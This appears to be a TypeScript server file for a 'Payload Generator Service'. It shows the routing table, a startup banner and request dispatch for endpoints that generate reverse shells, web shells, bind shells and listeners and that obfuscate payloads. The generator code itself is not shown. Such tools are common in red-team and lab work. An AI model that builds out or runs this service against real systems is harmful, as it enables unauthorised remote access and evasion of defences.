const router: Record<string, Record<string, (req: Request) => Promise<Response> | Response>> = {
  GET: {
    '/': handleRoot(),
    '/types': handleGetTypes(),
    '/encodings': handleGetEncodings(),
  },
  POST: {
    '/generate/reverse-shell': handleGenerateReverseShell,
    '/generate/web-shell': handleGenerateWebShell,
    '/generate/bind-shell': handleGenerateBindShell,
    '/generate/listener': handleGenerateListener,
    '/obfuscate': handleObfuscate,
  },
};

// ============================================================================
// Server
// ============================================================================

const PORT = 3064;

console.log(`
╔═══════════════════════════════════════════════════════════╗
║          Payload Generator Service v1.0.0                  ║
║     Comprehensive Reverse Shell & Payload Generator         ║
╠═══════════════════════════════════════════════════════════╣
║  Port: ${PORT}                                               ║
║  Status: Running                                           ║
╠═══════════════════════════════════════════════════════════╣
║  Available Endpoints:                                      ║
║  • GET  /              - Service Info                      ║
║  • GET  /types         - List Payload Types                ║
║  • GET  /encodings     - List Encodings                    ║
║  • POST /generate/reverse-shell                            ║
║  • POST /generate/web-shell                                ║
║  • POST /generate/bind-shell                               ║
║  • POST /generate/listener                                 ║
║  • POST /obfuscate                                         ║
╚═══════════════════════════════════════════════════════════╝
`);

serve({
  port: PORT,
  async fetch(req: Request) {
    const url = new URL(req.url);
    const path = url.pathname;
    const method = req.method.toUpperCase();

    // Handle CORS preflight
    if (method === 'OPTIONS') {
      return handleCors(req);
    }

    // Route request
    const routeHandler = router[method]?.[path];
    
    if (routeHandler) {
      if (typeof routeHandler === 'function') {
        return routeHandler(req);
      }
      return routeHandler;
    }

    // 404 for unknown routes
    return jsonResponse({ error: 'Not Found', message: `No endpoint found for ${method} ${path}` }, 404);
  },
});

console.log(`[*] Payload Generator service started on port ${PORT}`);
